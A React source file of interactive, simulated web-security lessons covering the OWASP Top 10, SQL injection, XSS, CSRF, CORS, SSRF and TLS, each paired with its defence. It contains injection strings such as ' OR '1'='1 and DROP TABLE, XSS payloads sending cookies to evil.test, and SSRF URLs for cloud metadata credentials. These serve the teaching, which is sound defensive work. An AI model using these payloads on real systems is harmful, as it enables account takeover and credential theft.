import { useState } from 'react';
import { Demo, Seg, Check, Btn, Stat } from '../playbook/ui.jsx';
import { CodeBox, Verdict } from './sx.jsx';
import { escapeHtml, sha256 } from './util.js';
import { Siege } from './sims/Siege.jsx';

/* ───────────────────────── 01 · OWASP Top 10 (2025) ───────────────────────── */
const OWASP = [
  { id: 'A01', name: 'Broken Access Control', ctl: 'Server-side authorisation on every endpoint', atk: 'Changes /invoice/1001 to /invoice/1002 and reads another customer’s data' },
  { id: 'A02', name: 'Security Misconfiguration', ctl: 'Hardened defaults, no debug in production', atk: 'Logs in to /admin with admin / admin' },
  { id: 'A03', name: 'Software Supply Chain Failures', ctl: 'Dependency scanning and patching', atk: 'Fires a public exploit at an unpatched library' },
  { id: 'A04', name: 'Cryptographic Failures', ctl: 'HTTPS + strong encryption at rest', atk: 'Sniffs traffic and reads the unencrypted database backup' },
  { id: 'A05', name: 'Injection', ctl: 'Parameterised queries + output encoding', atk: 'Types a quote and boolean logic into the login form' },
  { id: 'A06', name: 'Insecure Design', ctl: 'Threat modelling before building', atk: 'Reuses a one-time coupon 10,000 times — the flow never limited it' },
  { id: 'A07', name: 'Authentication Failures', ctl: 'MFA, rate limits, slow password hashing', atk: 'Credential-stuffs leaked passwords against /login' },
  { id: 'A08', name: 'Software or Data Integrity Failures', ctl: 'Signed updates and verified data', atk: 'Sends a tampered update that the app accepts without checking its signature' },
  { id: 'A09', name: 'Logging & Alerting Failures', ctl: 'Central logs with alerts', atk: 'Attacks for weeks — nobody notices' },
  { id: 'A10', name: 'Mishandling of Exceptional Conditions', ctl: 'Errors handled, and access denied when a check fails', atk: 'Makes the permission check crash, and the app lets the request through' },
];

export function OwaspDemo() {
  const [on, setOn] = useState({});
  const [ran, setRan] = useState(false);
  const toggle = (id) => { setOn((o) => ({ ...o, [id]: !o[id] })); setRan(false); };
  const preset = (ids) => { setOn(Object.fromEntries(ids.map((i) => [i, true]))); setRan(false); };
  const open = OWASP.filter((o) => !on[o.id]);
  const covered = OWASP.length - open.length;
  const risk = open.length === 0 ? 'Low' : open.length <= 3 ? 'Medium' : open.length <= 6 ? 'High' : 'Critical';
  return (
    <Demo
      stage={<>
        <p className="pb-hintline">Attacks never stop coming. Click a gate or a tile to <b>switch on that defence</b>. Red = still open, green = defended.</p>
        <Siege gates={OWASP} on={on} toggle={toggle} />
        <div className="sx-tiles">
          {OWASP.map((o) => (
            <button key={o.id} className={`sx-tile ${on[o.id] ? 'ok' : 'bad'}`} onClick={() => toggle(o.id)} aria-pressed={!!on[o.id]}>
              <span>{o.id}</span><b>{o.name}</b><small>{on[o.id] ? `✔ ${o.ctl}` : '✘ not handled'}</small>
            </button>
          ))}
        </div>
        <div className="pb-row"><Btn tone="primary" onClick={() => setRan(true)}>🕵️ Run attacker scan</Btn></div>
        {ran && (
          <ul className="pb-log">
            {OWASP.map((o) => <li key={o.id} className={on[o.id] ? 'ok' : 'bad'}>{on[o.id] ? `${o.id} blocked — ${o.ctl.toLowerCase()} stopped it.` : `${o.id} succeeded — attacker ${o.atk.charAt(0).toLowerCase()}${o.atk.slice(1)}.`}</li>)}
          </ul>
        )}
      </>}
      controls={<>
        <h4 className="pb-h4">Quick presets</h4>
        <Btn small onClick={() => preset([])}>Nothing handled</Btn>
        <Btn small onClick={() => preset(['A02', 'A03', 'A05'])}>Three quick wins</Btn>
        <Btn small onClick={() => preset(OWASP.map((o) => o.id))}>Everything covered</Btn>
      </>}
      stats={<>
        <Stat label="Categories covered" value={`${covered} / 10`} tone={covered === 10 ? 'ok' : covered >= 6 ? 'warn' : 'bad'} />
        <Stat label="Exposed to attack" value={open.length} tone={open.length === 0 ? 'ok' : 'bad'} />
        <Stat label="Breach risk" value={risk} tone={risk === 'Low' ? 'ok' : risk === 'Medium' ? 'warn' : 'bad'} />
      </>}
      note="Notice how many of these controls are habits (authorisation checks, patching, logging) rather than expensive products. The rest of this course turns each into something you can build."
    />
  );
}

/* ───────────────────────── 02 · SQL injection ───────────────────────── */
const USERS = [
  { id: 1, name: 'admin', pass: 'Tr0ub4dor&3', role: 'admin' },
  { id: 2, name: 'maya', pass: 'blue-kite-42', role: 'user' },
  { id: 3, name: 'sam', pass: 'correct-horse', role: 'user' },
];
function evalUnsafe(u, p) {
  const drop = /;\s*drop\s+table\s+users/i;
  if (drop.test(u) || drop.test(p)) return { dropped: true, rows: [] };
  const comment = u.match(/^([^']*)'\s*(--|#)/);                 // admin'--  → password check commented out
  if (comment) { const r = USERS.find((x) => x.name === comment[1]); return { rows: r ? [r] : [] }; }
  const taut = /'\s*or\s+['"]?(\w+)['"]?\s*=\s*['"]?\1/i;         // ' OR '1'='1  → condition always true
  if (taut.test(u) || taut.test(p)) return { rows: USERS };
  const r = USERS.find((x) => x.name === u && x.pass === p);
  return { rows: r ? [r] : [] };
}
const SQLI_PRESETS = [
  { l: 'Normal login', u: 'maya', p: 'blue-kite-42' },
  { l: 'Wrong password', u: 'maya', p: 'guess' },
  { l: "admin'--", u: "admin'--", p: 'anything' },
  { l: "' OR '1'='1", u: 'nobody', p: "' OR '1'='1" },
  { l: 'DROP TABLE', u: "x'; DROP TABLE users;--", p: 'x' },
];
export function SqlInjectionDemo() {
  const [param, setParam] = useState(false);
  const [u, setU] = useState("admin'--");
  const [p, setP] = useState('anything');
  const [dropped, setDropped] = useState(false);
  const [res, setRes] = useState(null);
  const query = param
    ? 'SELECT * FROM users\n WHERE name = ?   -- value sent separately\n   AND pass = ?   -- value sent separately'
    : `SELECT * FROM users\n WHERE name = '${u}'\n   AND pass = '${p}'`;
  const submit = () => {
    if (dropped) { setRes({ err: 'ERROR: relation "users" does not exist — the table is gone.' }); return; }
    if (param) { const r = USERS.find((x) => x.name === u && x.pass === p); setRes({ rows: r ? [r] : [] }); return; }
    const out = evalUnsafe(u, p);
    if (out.dropped) setDropped(true);
    setRes(out);
  };
  const pick = (x) => { setU(x.u); setP(x.p); setRes(null); };
  const who = res?.rows?.[0];
  return (
    <Demo
      stage={<>
        <div className="sx-form">
          <label>Username<input value={u} onChange={(e) => { setU(e.target.value); setRes(null); }} spellCheck={false} /></label>
          <label>Password<input value={p} onChange={(e) => { setP(e.target.value); setRes(null); }} spellCheck={false} /></label>
          <Btn tone="primary" onClick={submit}>Log in</Btn>
        </div>
        <div className="pb-row">{SQLI_PRESETS.map((x) => <Btn key={x.l} small onClick={() => pick(x)}>{x.l}</Btn>)}</div>
        <CodeBox label={param ? 'Query sent to the database (structure is fixed)' : 'Query the server actually builds'} tone={param ? 'ok' : 'bad'}>{query}</CodeBox>
        {param && <CodeBox label="Bound parameters (treated purely as data)">{JSON.stringify([u, p])}</CodeBox>}
        {res?.err && <Verdict tone="bad">{res.err}</Verdict>}
        {res && !res.err && (who
          ? <Verdict tone={param || (u === 'maya' && p === 'blue-kite-42') ? 'ok' : 'bad'}>{param || (u === 'maya' && p === 'blue-kite-42') ? `✅ Logged in as ${who.name} (${who.role}).` : `💥 Logged in as ${who.name} (${who.role}) — ${res.rows.length > 1 ? `the query returned ALL ${res.rows.length} users` : 'the password check was commented out'}!`}</Verdict>
          : <Verdict tone="info">❌ No matching user — login refused.</Verdict>)}
        {dropped && <Verdict tone="bad">💥 The users table was dropped. (Many drivers refuse stacked statements, but some configurations allow them.)</Verdict>}
      </>}
      controls={<>
        <Check label="Parameterised queries" checked={param} onChange={(v) => { setParam(v); setRes(null); }} hint="Send SQL and values separately." />
        <Btn small onClick={() => { setDropped(false); setRes(null); }} disabled={!dropped}>♻️ Restore users table</Btn>
        <p className="pb-dim small">Simulated in-memory database — nothing real is queried. Passwords are shown in clear only to keep the demo readable (see lesson 9).</p>
      </>}
      stats={<>
        <Stat label="Mode" value={param ? 'Parameterised' : 'String concat'} tone={param ? 'ok' : 'bad'} />
        <Stat label="Rows returned" value={res?.rows ? res.rows.length : '—'} tone={!param && res?.rows?.length > 1 ? 'bad' : ''} />
        <Stat label="Table status" value={dropped ? 'DROPPED' : 'intact'} tone={dropped ? 'bad' : 'ok'} />
      </>}
      note="With concatenation, the quote in the input closes your string and what follows becomes SQL. With parameters the database never parses the values as SQL, so the same text is just a strange (wrong) username."
    />
  );
}

/* ───────────────────────── 03 · XSS ───────────────────────── */
function sanitise(s) {
  const noScripts = s.replace(/<script[\s\S]*?<\/script\s*>/gi, '');
  return noScripts.split(/(<\/?(?:b|i)>)/i).map((seg, i) => (i % 2 ? seg.toLowerCase() : escapeHtml(seg.replace(/<[^>]*>/g, '')))).join('');
}
function parseBrowser(html) {
  const scripts = [];
  let h = html.replace(/<script[^>]*>([\s\S]*?)<\/script\s*>/gi, (_, js) => { scripts.push(js.trim() || '(inline script)'); return ''; });
  h = h.replace(/<(\w+)[^>]*\son\w+\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)[^>]*>/gi, (_, tag, js) => { scripts.push(`<${tag}> event handler: ${js.replace(/^["']|["']$/g, '')}`); return ''; });
  const un = (t) => t.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&');
  const nodes = []; let bold = false; let ital = false;
  h.split(/(<\/?(?:b|i)>)/i).forEach((seg, i) => {
    const t = seg.toLowerCase();
    if (i % 2) { if (t === '<b>') bold = true; else if (t === '</b>') bold = false; else if (t === '<i>') ital = true; else ital = false; return; }
    const text = un(seg.replace(/<[^>]*>/g, ''));
    if (text) nodes.push({ text, bold, ital });
  });
  return { nodes, scripts };
}
const XSS_PAYLOADS = [
  { l: 'Friendly comment', v: 'Great post! <b>Loved</b> the diagrams.' },
  { l: '<script> cookie theft', v: "<script>fetch('https://evil.test/c?d=' + document.cookie)</script>Nice article" },
  { l: '<img onerror>', v: '<img src=x onerror="document.location=\'https://evil.test/?c=\'+document.cookie">' },
];
export function XssDemo() {
  const [mode, setMode] = useState('raw');
  const [text, setText] = useState(XSS_PAYLOADS[1].v);
  const [posted, setPosted] = useState(XSS_PAYLOADS[1].v);
  const html = mode === 'raw' ? posted : mode === 'escaped' ? escapeHtml(posted) : sanitise(posted);
  const { nodes, scripts } = parseBrowser(html);
  const hit = scripts.length > 0;
  return (
    <Demo
      stage={<>
        <textarea className="sx-area" rows={3} value={text} onChange={(e) => setText(e.target.value)} spellCheck={false} aria-label="Comment text" />
        <div className="pb-row">
          <Btn tone="primary" onClick={() => setPosted(text)}>Post comment</Btn>
          {XSS_PAYLOADS.map((x) => <Btn key={x.l} small onClick={() => { setText(x.v); setPosted(x.v); }}>{x.l}</Btn>)}
        </div>
        <CodeBox label="HTML the server sends to every visitor" tone={mode === 'raw' ? 'bad' : 'ok'}>{html}</CodeBox>
        <div className="sx-page">
          <small>What a visitor’s page shows (simulated browser)</small>
          <p>{nodes.length ? nodes.map((n, i) => <span key={i} style={{ fontWeight: n.bold ? 800 : 400, fontStyle: n.ital ? 'italic' : 'normal' }}>{n.text}</span>) : <em className="pb-dim">(nothing visible)</em>}</p>
        </div>
        {hit
          ? <Verdict tone="bad">💥 A real browser would now execute attacker code in the visitor’s session:<br />{scripts.map((s, i) => <code key={i}>{s}</code>)}<br />→ cookies / tokens leave for <code>evil.test</code>. (Nothing is executed in this demo.)</Verdict>
          : <Verdict tone="ok">✅ No script runs. The payload is shown as inert text or removed.</Verdict>}
      </>}
      controls={<Seg label="How the page prints the comment" value={mode} onChange={setMode} options={[{ v: 'raw', l: 'Raw HTML', t: 'innerHTML / v-html' }, { v: 'escaped', l: 'Escaped', t: 'Framework default' }, { v: 'sanitised', l: 'Sanitised', t: 'Allow-list <b> <i>' }]} />}
      stats={<>
        <Stat label="Output handling" value={mode === 'raw' ? 'none' : mode} tone={mode === 'raw' ? 'bad' : 'ok'} />
        <Stat label="Scripts executed" value={scripts.length} tone={hit ? 'bad' : 'ok'} />
        <Stat label="Formatting kept" value={nodes.some((n) => n.bold || n.ital) ? 'yes' : 'no'} />
      </>}
      note={'Escaping turns "<" into "&lt;" so the browser shows the characters instead of running them. A sanitiser allows a few safe tags (here b and i) and removes everything else. Both are output-side defences; a Content Security Policy (lesson 15) is the safety net.'}
    />
  );
}

/* ───────────────────────── 04 · CSRF ───────────────────────── */
export function CsrfDemo() {
  const [same, setSame] = useState('none');
  const [token, setToken] = useState(false);
  const [atk, setAtk] = useState('post');
  const [res, setRes] = useState(null);
  const [balance, setBalance] = useState(5000);
  const launch = () => {
    // Does the browser attach the bank cookie to this cross-site request?
    const sent = same === 'none' ? true : same === 'lax' ? atk === 'link' : false;
    let r;
    if (!sent) r = { ok: false, code: 401, why: `Browser did not send the session cookie (SameSite=${same}) → the bank sees an anonymous request.` };
    else if (token) r = { ok: false, code: 403, why: 'Cookie was sent, but the request has no valid CSRF token — attacker pages cannot read it. Request rejected.' };
    else { r = { ok: true, code: 200, why: 'Cookie sent + no token required → the bank treats it as a genuine request.' }; setBalance(0); }
    setRes(r);
  };
  const reset = () => { setBalance(5000); setRes(null); };
  const desc = { post: 'Hidden auto-submitting form: POST /transfer', link: 'Victim clicks a link: top-level GET /transfer?to=evil', img: 'Invisible <img src="/transfer?to=evil"> (GET, no click)' }[atk];
  return (
    <Demo
      stage={<>
        <div className="sx-sites">
          <div className="sx-site"><b>🏦 bank.test</b><small>you are logged in · session cookie stored</small><strong>Balance ${balance.toLocaleString('en-US')}</strong></div>
          <span className="sx-arrow">⟵ forged request ⟵</span>
          <div className="sx-site evil"><b>😈 cute-cats.evil.test</b><small>{desc}</small></div>
        </div>
        <div className="pb-row"><Btn tone="primary" onClick={launch}>Visit the malicious page</Btn><Btn small onClick={reset}>♻️ Reset</Btn></div>
        {res && <Verdict tone={res.ok ? 'bad' : 'ok'}>{res.ok ? '💥 ' : '🛡️ '}HTTP {res.code} — {res.why}</Verdict>}
      </>}
      controls={<>
        <Seg label="Attack type" value={atk} onChange={(v) => { setAtk(v); setRes(null); }} options={[{ v: 'post', l: 'POST form' }, { v: 'link', l: 'Link click' }, { v: 'img', l: 'Hidden <img>' }]} />
        <Seg label="Session cookie SameSite" value={same} onChange={(v) => { setSame(v); setRes(null); }} options={[{ v: 'none', l: 'None' }, { v: 'lax', l: 'Lax' }, { v: 'strict', l: 'Strict' }]} />
        <Check label="Require anti-CSRF token" checked={token} onChange={(v) => { setToken(v); setRes(null); }} hint="Random per-session value checked on every write." />
      </>}
      stats={<>
        <Stat label="Balance" value={`$${balance.toLocaleString('en-US')}`} tone={balance === 0 ? 'bad' : 'ok'} />
        <Stat label="SameSite" value={same} tone={same === 'none' ? 'bad' : 'ok'} />
        <Stat label="CSRF token" value={token ? 'required' : 'off'} tone={token ? 'ok' : 'warn'} />
      </>}
      note="SameSite=Lax still lets cookies travel on top-level link navigations, which is why a state-changing GET endpoint stays dangerous. Tokens work regardless of the cookie setting — use both."
    />
  );
}

/* ───────────────────────── 05 · CORS ───────────────────────── */
export function CorsDemo() {
  const [cfg, setCfg] = useState('reflect');
  const [creds, setCreds] = useState(true);
  const [origin, setOrigin] = useState('https://evil.test');
  const TRUSTED = 'https://app.example.com';
  let acao = null;
  if (cfg === 'star') acao = '*'; else if (cfg === 'reflect') acao = origin; else if (cfg === 'list') acao = origin === TRUSTED ? origin : null;
  const acac = creds && acao && acao !== '*';
  // Browser decision for a fetch(..., { credentials: 'include' })
  let readable; let reason;
  if (!acao) { readable = false; reason = 'No matching Access-Control-Allow-Origin → the browser hides the response from the script.'; }
  else if (acao === '*') { readable = false; reason = 'Browsers refuse "*" when the request includes credentials — the script cannot read it.'; }
  else if (acao !== origin) { readable = false; reason = 'Allowed origin does not match the requesting origin.'; }
  else if (!acac) { readable = false; reason = 'Credentialed request needs Access-Control-Allow-Credentials: true — blocked.'; }
  else { readable = true; reason = 'Origin matches and credentials are allowed → the script can read the logged-in response.'; }
  const leak = readable && origin !== TRUSTED;
  return (
    <Demo
      stage={<>
        <div className="sx-sites">
          <div className={`sx-site ${origin === TRUSTED ? '' : 'evil'}`}><b>{origin === TRUSTED ? '✅ app.example.com' : '😈 evil.test'}</b><small>fetch("https://api.example.com/me", {'{'} credentials: "include" {'}'})</small></div>
          <span className="sx-arrow">⟶ Origin: {origin} ⟶</span>
          <div className="sx-site"><b>🗄️ api.example.com</b><small>returns the logged-in user’s profile as JSON</small></div>
        </div>
        <CodeBox label="Response headers from the API">{acao ? `Access-Control-Allow-Origin: ${acao}\n${acac ? 'Access-Control-Allow-Credentials: true' : '(no Allow-Credentials header)'}` : '(no CORS headers)'}</CodeBox>
        <Verdict tone={leak ? 'bad' : readable ? 'ok' : 'info'}>{leak ? '💥 ' : readable ? '✅ ' : '🛡️ '}{reason}</Verdict>
        {leak && <CodeBox label="What evil.test can now read" tone="bad">{'{ "name": "Maya", "email": "maya@example.com", "apiKey": "…" }'}</CodeBox>}
        <p className="pb-flag">The request itself still reached the server in every case — CORS only controls whether the <b>script may read the answer</b>. Server-side authorisation is still required.</p>
      </>}
      controls={<>
        <Seg label="Page making the request" value={origin} onChange={setOrigin} options={[{ v: TRUSTED, l: 'Trusted app' }, { v: 'https://evil.test', l: 'Evil site' }]} />
        <Seg label="API CORS policy" value={cfg} onChange={setCfg} options={[{ v: 'none', l: 'None' }, { v: 'star', l: '*' }, { v: 'reflect', l: 'Reflect Origin' }, { v: 'list', l: 'Allow-list' }]} />
        <Check label="Allow credentials (cookies)" checked={creds} onChange={setCreds} />
      </>}
      stats={<>
        <Stat label="Script can read response" value={readable ? 'yes' : 'no'} tone={leak ? 'bad' : readable ? 'ok' : ''} />
        <Stat label="Data leaked to attacker" value={leak ? 'YES' : 'no'} tone={leak ? 'bad' : 'ok'} />
        <Stat label="Policy" value={{ none: 'none', star: 'wildcard', reflect: 'reflect (unsafe)', list: 'allow-list' }[cfg]} tone={cfg === 'reflect' ? 'bad' : cfg === 'list' ? 'ok' : 'warn'} />
      </>}
      note="“Reflect Origin + credentials” looks like an allow-list but trusts every website. A real allow-list compares the incoming origin to exact trusted values and returns only a match."
    />
  );
}

/* ───────────────────────── 06 · SSRF ───────────────────────── */
const SSRF_TARGETS = [
  { id: 'public', l: 'Public image', url: 'https://images.example.com/cat.png', host: 'images.example.com', ip: '93.184.216.34', kind: 'public', body: '🖼️ cat.png (image bytes)' },
  { id: 'meta', l: 'Cloud metadata', url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/web-role', host: '169.254.169.254', ip: '169.254.169.254', kind: 'private', body: '{ "AccessKeyId": "ASIA…EXAMPLE", "SecretAccessKey": "wJal…EXAMPLEKEY", "Token": "IQoJ…" }' },
  { id: 'local', l: 'Localhost admin', url: 'http://localhost:8080/admin', host: 'localhost', ip: '127.0.0.1', kind: 'private', body: '<h1>Internal admin panel</h1> users · billing · deploy' },
  { id: 'internal', l: 'Internal database', url: 'http://10.0.0.5:5432/', host: '10.0.0.5', ip: '10.0.0.5', kind: 'private', body: 'PostgreSQL banner: server_version 15.4 — accepts unauthenticated internal connections' },
  { id: 'redirect', l: 'Redirector', url: 'https://evil.test/redirect?to=http://169.254.169.254/latest/meta-data/', host: 'evil.test', ip: '203.0.113.9', kind: 'redirect', body: '{ "AccessKeyId": "ASIA…EXAMPLE", … } (after redirect to metadata)' },
];
export function SsrfDemo() {
  const [allow, setAllow] = useState(false);
  const [block, setBlock] = useState(false);
  const [noRedir, setNoRedir] = useState(false);
  const [sel, setSel] = useState('meta');
  const t = SSRF_TARGETS.find((x) => x.id === sel);
  const evalT = (x) => {
    if (allow && x.host !== 'images.example.com') return { ok: false, why: 'Host is not on the allow-list.' };
    if (block && x.kind === 'private') return { ok: false, why: `Resolved IP ${x.ip} is private/loopback/link-local → blocked.` };
    if (x.kind === 'redirect') {
      if (noRedir) return { ok: false, why: 'Redirect refused — the server does not follow redirects.' };
      return { ok: true, why: 'Initial URL looked public, but the server followed the redirect to the metadata IP.' };
    }
    return { ok: true, why: x.kind === 'private' ? 'No check stopped the request to an internal address.' : 'Legitimate public image fetched.' };
  };
  const r = evalT(t);
  const bad = r.ok && t.kind !== 'public';
  const leaked = SSRF_TARGETS.filter((x) => x.kind !== 'public' && evalT(x).ok).length;
  return (
    <Demo
      stage={<>
        <div className="sx-form one">
          <label>Image URL to preview<input value={t.url} readOnly /></label>
        </div>
        <div className="pb-row">{SSRF_TARGETS.map((x) => <Btn key={x.id} small tone={x.id === sel ? 'primary' : ''} onClick={() => setSel(x.id)}>{x.l}</Btn>)}</div>
        <div className="sx-sites">
          <div className="sx-site"><b>🌐 Your server</b><small>lives inside the VPC</small></div>
          <span className="sx-arrow">{r.ok ? '⟶ request sent ⟶' : '✋ stopped'}</span>
          <div className={`sx-site ${t.kind === 'public' ? '' : 'evil'}`}><b>{t.kind === 'public' ? '🌍 Public internet' : t.kind === 'redirect' ? '😈 Attacker redirector' : '🔒 Private network'}</b><small>{t.host} → {t.ip}</small></div>
        </div>
        <Verdict tone={bad ? 'bad' : r.ok ? 'ok' : 'info'}>{bad ? '💥 ' : r.ok ? '✅ ' : '🛡️ '}{r.why}</Verdict>
        {r.ok && <CodeBox label="Response returned to the attacker" tone={bad ? 'bad' : ''}>{t.body}</CodeBox>}
      </>}
      controls={<>
        <Check label="Allow-list of hostnames" checked={allow} onChange={setAllow} hint="Only images.example.com may be fetched." />
        <Check label="Block private / link-local IPs" checked={block} onChange={setBlock} hint="Resolve DNS, then check the IP." />
        <Check label="Do not follow redirects" checked={noRedir} onChange={setNoRedir} />
      </>}
      stats={<>
        <Stat label="Internal targets reachable" value={`${leaked} / 4`} tone={leaked === 0 ? 'ok' : 'bad'} />
        <Stat label="Selected target" value={r.ok ? (bad ? 'LEAKS' : 'allowed') : 'blocked'} tone={bad ? 'bad' : 'ok'} />
        <Stat label="Public image still works" value={evalT(SSRF_TARGETS[0]).ok ? 'yes' : 'no'} tone={evalT(SSRF_TARGETS[0]).ok ? 'ok' : 'warn'} />
      </>}
      note="Try only “Block private IPs” and then the redirector: the first URL is public, so it passes the check and the redirect delivers the attack. Layers matter. (Credentials shown are fake placeholders.)"
    />
  );
}

/* ───────────────────────── 07 · HTTPS & TLS ───────────────────────── */
const HANDSHAKE = ['ClientHello — “I support TLS 1.3, these ciphers”', 'ServerHello + certificate — “I am bank.test, signed by a trusted CA”', 'Client verifies chain, name, expiry — then both sides run key exchange', 'Shared session key derived (never sent over the wire)', 'Finished — encrypted application data begins'];
function cipherText(seed) {
  const h = sha256(seed) + sha256(seed + '2');
  return h.slice(0, 96).replace(/(.{32})/g, '$1\n').trim();
}
export function TlsDemo() {
  const [setup, setSetup] = useState('http');
  const [attacker, setAttacker] = useState('passive');
  const [hsts, setHsts] = useState(false);
  const [ignore, setIgnore] = useState(false);
  const [step, setStep] = useState(0);
  // Which protocol does the password actually travel over?
  let proto = 'https'; let note = '';
  if (setup === 'http') { proto = 'http'; note = 'This site offers no HTTPS at all — everything is plain text.'; }
  else if (setup === 'redir') {
    if (hsts) note = 'HSTS: the browser upgraded http:// to https:// itself, before any packet left the machine.';
    else if (attacker === 'strip') { proto = 'http'; note = 'The first request went out over HTTP. The attacker removed the redirect to HTTPS and keeps the victim on plain HTTP.'; }
    else note = 'The first request is plain HTTP (visible to a sniffer); the server then redirects to HTTPS, so the password itself is sent over TLS.';
  }
  let leaked = false; let verdict = '';
  if (proto === 'http') { leaked = true; verdict = 'The login travelled in clear text — anyone on the network read it.'; }
  else if (attacker === 'mitm') {
    if (ignore) { leaked = true; verdict = 'The attacker presented a fake certificate and the user clicked through the warning, so the “secure” connection ended at the attacker.'; }
    else verdict = 'The browser rejected the fake certificate and showed a warning. The user stopped — nothing leaked.';
  } else if (attacker === 'strip') verdict = setup === 'redir' ? 'SSL-strip failed: HSTS made the browser refuse plain HTTP for this domain.' : 'Nothing to strip: the connection was HTTPS from the start.';
  else verdict = 'The attacker sees only encrypted bytes (and the server name). The credentials stay private.';
  const wire = proto === 'http'
    ? 'POST /login HTTP/1.1\nHost: bank.test\nCookie: session=7f3a9c…\n\nuser=maya&password=hunter2'
    : (attacker === 'mitm' && ignore) ? 'POST /login HTTP/1.1   ← decrypted by the attacker\n\nuser=maya&password=hunter2'
      : cipherText('maya-hunter2-' + attacker);
  return (
    <Demo
      stage={<>
        <div className="sx-sites">
          <div className="sx-site"><b>👩 Maya’s browser</b><small>{setup === 'https' ? 'types https://bank.test' : 'opens bank.test'}</small></div>
          <span className="sx-arrow">{attacker === 'passive' ? '👀 sniffer on café Wi-Fi' : attacker === 'mitm' ? '😈 man-in-the-middle' : '✂️ SSL-strip proxy'}</span>
          <div className="sx-site"><b>🏦 bank.test</b><small>real server</small></div>
        </div>
        {note && <p className="pb-flag warn">{note}</p>}
        <CodeBox label="What the attacker captures from the login request" tone={leaked ? 'bad' : 'ok'}>{wire}</CodeBox>
        <Verdict tone={leaked ? 'bad' : 'ok'}>{leaked ? '💥 ' : '🛡️ '}{verdict}</Verdict>
        <div className="sx-steps">
          <small>TLS handshake — step through it</small>
          {HANDSHAKE.map((h, i) => <div key={i} className={i < step ? 'done' : i === step ? 'now' : ''}><span>{i + 1}</span>{h}</div>)}
          <div className="pb-row"><Btn small onClick={() => setStep((s) => Math.min(s + 1, HANDSHAKE.length))}>Next step ▶</Btn><Btn small onClick={() => setStep(0)}>Restart</Btn></div>
        </div>
      </>}
      controls={<>
        <Seg label="Site setup" value={setup} onChange={setSetup} options={[{ v: 'http', l: 'HTTP only', t: 'No TLS at all' }, { v: 'redir', l: 'Typed http://', t: 'HTTPS exists; user starts on HTTP and is redirected' }, { v: 'https', l: 'HTTPS', t: 'Always HTTPS' }]} />
        <Seg label="Attacker on the network" value={attacker} onChange={setAttacker} options={[{ v: 'passive', l: 'Sniffer' }, { v: 'mitm', l: 'Fake cert' }, { v: 'strip', l: 'SSL-strip' }]} />
        <Check label="HSTS active for this site" checked={hsts} onChange={setHsts} hint="Browser always upgrades to HTTPS." />
        <Check label="User ignores the certificate warning" checked={ignore} onChange={setIgnore} />
      </>}
      stats={<>
        <Stat label="Transport used" value={proto === 'http' ? 'HTTP ✘' : 'HTTPS 🔒'} tone={proto === 'http' ? 'bad' : 'ok'} />
        <Stat label="Password exposed" value={leaked ? 'YES' : 'no'} tone={leaked ? 'bad' : 'ok'} />
        <Stat label="HSTS" value={hsts ? 'on' : 'off'} tone={hsts ? 'ok' : 'warn'} />
      </>}
      note="Encryption alone is not enough — authentication matters too. TLS only protects you if the browser verifies the certificate; clicking through a warning hands the attacker the connection."
    />
  );
}
